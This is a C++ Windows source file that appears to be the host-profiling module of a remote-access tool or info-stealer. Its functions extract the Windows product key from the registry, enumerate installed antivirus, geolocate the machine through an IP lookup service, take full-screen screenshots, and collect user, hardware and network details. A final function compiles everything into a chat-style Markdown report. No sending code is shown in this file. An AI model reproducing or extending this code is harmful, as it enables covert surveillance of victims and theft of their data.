#include "sysinfo.h"
#include "utils.h"
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <iphlpapi.h>
#include <psapi.h>
#include <tlhelp32.h>
#include <intrin.h>
#include <lm.h>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <iostream>
#include <sstream>
#include <iomanip>
#include <fstream>
#include <chrono>
#include <thread>
#include <algorithm>
#include <gdiplus.h>

#pragma comment(lib, "gdiplus.lib")

#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "ws2_32.lib")

namespace sysinfo {

std::string get_computer_name() {
    char buffer[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buffer);
    if (GetComputerNameA(buffer, &size)) {
        return std::string(buffer);
    }
    return "Unknown";
}

std::string get_username() {
    char buffer[256];
    DWORD size = sizeof(buffer);
    if (GetUserNameA(buffer, &size)) {
        return std::string(buffer);
    }
    return "Unknown";
}

std::string get_os_version() {
    typedef LONG (WINAPI* tRTLGETVERSION)(PRTL_OSVERSIONINFOEXW);
    tRTLGETVERSION pRtlGetVersion = (tRTLGETVERSION)GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlGetVersion");
    
    if (pRtlGetVersion) {
        RTL_OSVERSIONINFOEXW osvi;
        osvi.dwOSVersionInfoSize = sizeof(osvi);
        if (pRtlGetVersion(&osvi) == 0) {
            std::ostringstream oss;
            oss << "Windows " << osvi.dwMajorVersion << "." << osvi.dwMinorVersion;
            oss << " Build " << osvi.dwBuildNumber;
            
            if (osvi.dwMajorVersion == 10 && osvi.dwMinorVersion == 0) {
                if (osvi.dwBuildNumber >= 22000)
                    oss << " (Windows 11)";
                else
                    oss << " (Windows 10)";
            } else if (osvi.dwMajorVersion == 6 && osvi.dwMinorVersion == 3) {
                oss << " (Windows 8.1)";
            } else if (osvi.dwMajorVersion == 6 && osvi.dwMinorVersion == 2) {
                oss << " (Windows 8)";
            } else if (osvi.dwMajorVersion == 6 && osvi.dwMinorVersion == 1) {
                oss << " (Windows 7)";
            }
            return oss.str();
        }
    }
    return "Unknown OS";
}

std::string get_cpu_info() {
    char cpu_brand[0x40] = {0};
    int cpu_info[4] = {-1};
    
    // Get CPU brand string
    __cpuid(cpu_info, 0x80000000);
    unsigned int nExIds = cpu_info[0];
    
    if (nExIds >= 0x80000004) {
        __cpuid(cpu_info, 0x80000002);
        memcpy(cpu_brand, cpu_info, sizeof(cpu_info));
        __cpuid(cpu_info, 0x80000003);
        memcpy(cpu_brand + 16, cpu_info, sizeof(cpu_info));
        __cpuid(cpu_info, 0x80000004);
        memcpy(cpu_brand + 32, cpu_info, sizeof(cpu_info));
    }
    
    std::string cpu_name = cpu_brand;
    
    // Get core count
    SYSTEM_INFO sysInfo;
    GetSystemInfo(&sysInfo);
    DWORD core_count = sysInfo.dwNumberOfProcessors;
    
    std::ostringstream oss;
    oss << cpu_name << " | Cores: " << core_count;
    
    return oss.str();
}

std::string get_ram_info() {
    MEMORYSTATUSEX memInfo;
    memInfo.dwLength = sizeof(MEMORYSTATUSEX);
    GlobalMemoryStatusEx(&memInfo);
    
    DWORDLONG totalPhysMem = memInfo.ullTotalPhys;
    DWORDLONG freePhysMem = memInfo.ullAvailPhys;
    
    // Convert to MB
    double totalMB = totalPhysMem / (1024.0 * 1024.0);
    double freeMB = freePhysMem / (1024.0 * 1024.0);
    double usedMB = totalMB - freeMB;
    int usagePercent = memInfo.dwMemoryLoad;
    
    std::ostringstream oss;
    oss << std::fixed << std::setprecision(1);
    oss << "Total: " << totalMB << " MB | Used: " << usedMB << " MB | Free: " << freeMB << " MB | Usage: " << usagePercent << "%";
    
    return oss.str();
}

std::string get_disk_info() {
    std::ostringstream oss;
    
    DWORD drives = GetLogicalDrives();
    char drive_letter = 'A';
    
    for (int i = 0; i < 26; i++) {
        if (drives & (1 << i)) {
            char root_path[] = {char('A' + i), ':', '\\', '\0'};
            UINT type = GetDriveTypeA(root_path);
            
            if (type == DRIVE_FIXED || type == DRIVE_REMOVABLE || type == DRIVE_REMOTE) {
                ULARGE_INTEGER free_bytes, total_bytes, total_free_bytes;
                
                if (GetDiskFreeSpaceExA(root_path, &free_bytes, &total_bytes, &total_free_bytes)) {
                    double total_gb = total_bytes.QuadPart / (1024.0 * 1024.0 * 1024.0);
                    double free_gb = free_bytes.QuadPart / (1024.0 * 1024.0 * 1024.0);
                    double used_gb = total_gb - free_gb;
                    int usage_percent = (total_gb > 0) ? (int)((used_gb / total_gb) * 100) : 0;
                    
                    oss << root_path[0] << ": ";
                    oss << std::fixed << std::setprecision(1);
                    oss << "Total: " << total_gb << " GB, Used: " << used_gb << " GB, Free: " << free_gb << " GB (" << usage_percent << "%)";
                    oss << " | ";
                }
            }
        }
    }
    
    std::string result = oss.str();
    if (!result.empty() && result.length() > 3 && result.substr(result.length() - 3) == " | ") {
        result = result.substr(0, result.length() - 3);
    }
    
    return result.empty() ? "No drives found" : result;
}

std::string get_public_ip() {
    std::string ip = utils::http_get("https://api.ipify.org");
    if (ip.empty()) ip = "Unknown";
    return ip;
}

std::vector<std::string> get_local_ips() {
    std::vector<std::string> ips;
    
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        return ips;
    }
    
    char hostname[256];
    if (gethostname(hostname, sizeof(hostname)) == 0) {
        struct hostent* host = gethostbyname(hostname);
        if (host != NULL) {
            for (int i = 0; host->h_addr_list[i] != NULL; i++) {
                char ip[46]; // IPv6 maximum length
                sockaddr_in addr;
                addr.sin_addr.s_addr = *(unsigned long*)host->h_addr_list[i];
                addr.sin_family = AF_INET;
                
                // Use inet_ntoa for simplicity (IPv4 only)
                char* ip_str = inet_ntoa(addr.sin_addr);
                if (ip_str) {
                    ips.push_back(ip_str);
                }
            }
        }
    }
    
    WSACleanup();
    return ips;
}

std::string get_windows_key() {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", 0, KEY_READ | KEY_WOW64_64KEY, &hKey) != ERROR_SUCCESS)
        return "Unknown";

    BYTE digitalProductId[164];
    DWORD size = sizeof(digitalProductId);
    if (RegQueryValueExA(hKey, "DigitalProductId", NULL, NULL, digitalProductId, &size) != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        return "Unknown";
    }
    RegCloseKey(hKey);

    const char* chars = "BCDFGHJKMPQRTVWXY2346789";
    std::string key = "";
    int isWin8 = (digitalProductId[66] / 6) & 1;
    digitalProductId[66] = (digitalProductId[66] & 0xF7) | ((isWin8 & 2) * 4);

    int last = 0;
    for (int i = 24; i >= 0; i--) {
        int acc = 0;
        for (int j = 14; j >= 0; j--) {
            acc = acc * 256;
            acc = digitalProductId[j + 52] + acc;
            digitalProductId[j + 52] = (BYTE)(acc / 24);
            acc = acc % 24;
        }
        key = chars[acc] + key;
        last = acc;
    }

    if (isWin8 == 1) {
        std::string keyPart = key.substr(1, last);
        std::string rest = key.substr(last + 1);
        key = keyPart + "N" + rest;
    }

    for (int i = 5; i < key.length(); i += 6) {
        key.insert(i, "-");
    }

    return key.empty() ? "Unknown" : key;
}

std::string get_system_uuid() {
    HKEY hKey;
    LONG result;
    BYTE value[255];
    DWORD size = sizeof(value);
    
    result = RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\DESCRIPTION\\System\\BIOS", 0, KEY_READ, &hKey);
    if (result == ERROR_SUCCESS) {
        result = RegQueryValueExA(hKey, "SystemProductName", NULL, NULL, value, &size);
        if (result == ERROR_SUCCESS) {
            std::string product_name((char*)value);
            RegCloseKey(hKey);
            return product_name;
        }
        RegCloseKey(hKey);
    }
    
    return "Unknown";
}

std::string get_gpu_info() {
    std::string gpu_info = "Unknown";
    
    // Try to get GPU info from registry
    HKEY hKey;
    LONG result;
    
    result = RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Control\\Class\\{4d36e968-e325-11ce-bfc1-08002be10318}\\0000", 0, KEY_READ, &hKey);
    if (result == ERROR_SUCCESS) {
        char value[255];
        DWORD size = sizeof(value);
        
        if (RegQueryValueExA(hKey, "DriverDesc", NULL, NULL, (LPBYTE)value, &size) == ERROR_SUCCESS) {
            gpu_info = value;
        }
        
        RegCloseKey(hKey);
    }
    
    return gpu_info;
}

std::string get_screen_info() {
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    
    std::ostringstream oss;
    oss << width << "x" << height;
    
    return oss.str();
}


std::string get_av_status() {
    std::string av_status = "Unknown";
    
    // Try to get AV information using WMIC
    FILE* pipe = _popen("wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct get displayName, productState /format:list 2>nul", "r");
    if (pipe) {
        char buffer[512];
        std::string result;
        
        while (fgets(buffer, sizeof(buffer), pipe) != NULL) {
            result += buffer;
        }
        _pclose(pipe);
        
        if (!result.empty()) {
            std::istringstream iss(result);
            std::string line;
            std::vector<std::string> av_list;
            
            while (std::getline(iss, line)) {
                if (line.find("displayName=") == 0) {
                    std::string av_name = line.substr(12); // Skip "displayName="
                    av_list.push_back(av_name);
                }
            }
            
            if (!av_list.empty()) {
                std::ostringstream oss;
                oss << "Detected: ";
                for (size_t i = 0; i < av_list.size(); i++) {
                    oss << av_list[i];
                    if (i < av_list.size() - 1) oss << ", ";
                }
                av_status = oss.str();
            } else {
                av_status = "No AV detected";
            }
        } else {
            av_status = "No AV detected";
        }
    } else {
        // Try alternative method - check common AV processes
        const char* av_processes[] = {
            "MsMpEng.exe", "avp.exe", "bdagent.exe", "avguard.exe",
            "avastui.exe", "avgui.exe", "mbam.exe", "SophosUI.exe",
            "mcshield.exe", "fshoster32.exe"
        };
        
        std::vector<std::string> detected_avs;
        
        for (const auto& proc : av_processes) {
            HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (hSnapshot != INVALID_HANDLE_VALUE) {
                PROCESSENTRY32 pe32;
                pe32.dwSize = sizeof(PROCESSENTRY32);
                
                if (Process32First(hSnapshot, &pe32)) {
                    do {
                        if (_stricmp(pe32.szExeFile, proc) == 0) {
                            detected_avs.push_back(proc);
                            break;
                        }
                    } while (Process32Next(hSnapshot, &pe32));
                }
                CloseHandle(hSnapshot);
            }
        }
        
        if (!detected_avs.empty()) {
            std::ostringstream oss;
            oss << "Detected: ";
            for (size_t i = 0; i < detected_avs.size(); i++) {
                oss << detected_avs[i];
                if (i < detected_avs.size() - 1) oss << ", ";
            }
            av_status = oss.str();
        } else {
            av_status = "No AV detected";
        }
    }
    
    return av_status;
}

std::string get_location() {
    std::string location = "Unknown";
    std::string result = utils::http_get("http://ip-api.com/json/");
    
    if (!result.empty()) {
        // Parse JSON manually (simple parsing)
        std::string city, country, isp;
            
            size_t city_pos = result.find("city");
            if (city_pos != std::string::npos) {
                size_t colon_pos = result.find(':', city_pos);
                size_t quote1 = result.find('"', colon_pos + 1);
                size_t quote2 = result.find('"', quote1 + 1);
                if (quote1 != std::string::npos && quote2 != std::string::npos) {
                    city = result.substr(quote1 + 1, quote2 - quote1 - 1);
                }
            }
            
            size_t country_pos = result.find("country");
            if (country_pos != std::string::npos) {
                size_t colon_pos = result.find(':', country_pos);
                size_t quote1 = result.find('"', colon_pos + 1);
                size_t quote2 = result.find('"', quote1 + 1);
                if (quote1 != std::string::npos && quote2 != std::string::npos) {
                    country = result.substr(quote1 + 1, quote2 - quote1 - 1);
                }
            }
            
            size_t isp_pos = result.find("isp");
            if (isp_pos != std::string::npos) {
                size_t colon_pos = result.find(':', isp_pos);
                size_t quote1 = result.find('"', colon_pos + 1);
                size_t quote2 = result.find('"', quote1 + 1);
                if (quote1 != std::string::npos && quote2 != std::string::npos) {
                    isp = result.substr(quote1 + 1, quote2 - quote1 - 1);
                }
            }
            
            if (!city.empty() && !country.empty()) {
                std::ostringstream oss;
                oss << city << ", " << country;
                if (!isp.empty()) {
                    oss << " (" << isp << ")";
                }
                location = oss.str();
            }
        }
    
    return location;
}

std::string get_uptime() {
    DWORD uptime_ms = GetTickCount64();
    
    DWORD seconds = uptime_ms / 1000;
    DWORD minutes = seconds / 60;
    DWORD hours = minutes / 60;
    DWORD days = hours / 24;
    
    seconds %= 60;
    minutes %= 60;
    hours %= 24;
    
    std::ostringstream oss;
    
    if (days > 0) {
        oss << days << " day";
        if (days > 1) oss << "s";
        oss << ", ";
    }
    
    if (hours > 0 || days > 0) {
        oss << hours << " hour";
        if (hours != 1) oss << "s";
        oss << ", ";
    }
    
    if (minutes > 0 || hours > 0 || days > 0) {
        oss << minutes << " minute";
        if (minutes != 1) oss << "s";
        oss << ", ";
    }
    
    oss << seconds << " second";
    if (seconds != 1) oss << "s";
    
    return oss.str();
}

// Helper function to get encoder CLSID
static int GetEncoderClsid(const WCHAR* format, CLSID* pClsid) {
    UINT num = 0;
    UINT size = 0;
    
    Gdiplus::GetImageEncodersSize(&num, &size);
    if (size == 0) return -1;
    
    Gdiplus::ImageCodecInfo* pImageCodecInfo = (Gdiplus::ImageCodecInfo*)malloc(size);
    if (pImageCodecInfo == NULL) return -1;
    
    Gdiplus::GetImageEncoders(num, size, pImageCodecInfo);
    
    for (UINT i = 0; i < num; ++i) {
        if (wcscmp(pImageCodecInfo[i].MimeType, format) == 0) {
            *pClsid = pImageCodecInfo[i].Clsid;
            free(pImageCodecInfo);
            return i;
        }
    }
    
    free(pImageCodecInfo);
    return -1;
}

bool capture_screenshot(const std::string& filepath) {
    // Initialize GDI+
    Gdiplus::GdiplusStartupInput gdiplusStartupInput;
    ULONG_PTR gdiplusToken;
    Gdiplus::GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);
    
    HDC hdcScreen = GetDC(NULL);
    HDC hdcMem = CreateCompatibleDC(hdcScreen);
    
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    
    HBITMAP hBitmap = CreateCompatibleBitmap(hdcScreen, width, height);
    SelectObject(hdcMem, hBitmap);
    
    BitBlt(hdcMem, 0, 0, width, height, hdcScreen, 0, 0, SRCCOPY);
    
    // Create GDI+ Bitmap from HBITMAP
    Gdiplus::Bitmap* bitmap = new Gdiplus::Bitmap(hBitmap, NULL);
    
    // Get PNG encoder CLSID
    CLSID pngClsid;
    GetEncoderClsid(L"image/png", &pngClsid);
    
    // Save as PNG
    std::wstring wfilepath(filepath.begin(), filepath.end());
    Gdiplus::Status status = bitmap->Save(wfilepath.c_str(), &pngClsid, NULL);
    
    delete bitmap;
    DeleteObject(hBitmap);
    DeleteDC(hdcMem);
    ReleaseDC(NULL, hdcScreen);
    
    Gdiplus::GdiplusShutdown(gdiplusToken);
    
    return (status == Gdiplus::Ok);
}

std::string collect_all_info() {
    std::ostringstream oss;
    
    oss << "**🖥️ System Information**\n\n";
    
    oss << "**Computer:** " << get_computer_name() << "\n";
    oss << "**User:** " << get_username() << "\n";
    oss << "**OS:** " << get_os_version() << "\n";
    oss << "**Product ID:** " << get_windows_key() << "\n\n";
    
    oss << "**Hardware**\n";
    oss << "• CPU: " << get_cpu_info() << "\n";
    oss << "• RAM: " << get_ram_info() << "\n";
    oss << "• GPU: " << get_gpu_info() << "\n";
    oss << "• System: " << get_system_uuid() << "\n\n";
    
    oss << "**Storage**\n";
    oss << "• " << get_disk_info() << "\n\n";
    
    oss << "**Network**\n";
    oss << "• Public IP: " << get_public_ip() << "\n";
    
    std::vector<std::string> local_ips = get_local_ips();
    if (!local_ips.empty()) {
        oss << "• Local IPs: ";
        for (size_t i = 0; i < local_ips.size(); i++) {
            oss << local_ips[i];
            if (i < local_ips.size() - 1) oss << ", ";
        }
        oss << "\n";
    }
    
    oss << "\n";
    oss << "**Display**\n";
    oss << "• Resolution: " << get_screen_info() << "\n\n";
    
    // Add new information
    oss << "**Security**\n";
    oss << "• Antivirus: " << get_av_status() << "\n\n";
    
    oss << "**Location**\n";
    oss << "• Geolocation: " << get_location() << "\n\n";
    
    oss << "**Uptime**\n";
    oss << "• System Uptime: " << get_uptime() << "\n\n";
    
    return oss.str();
}

} // namespace sysinfo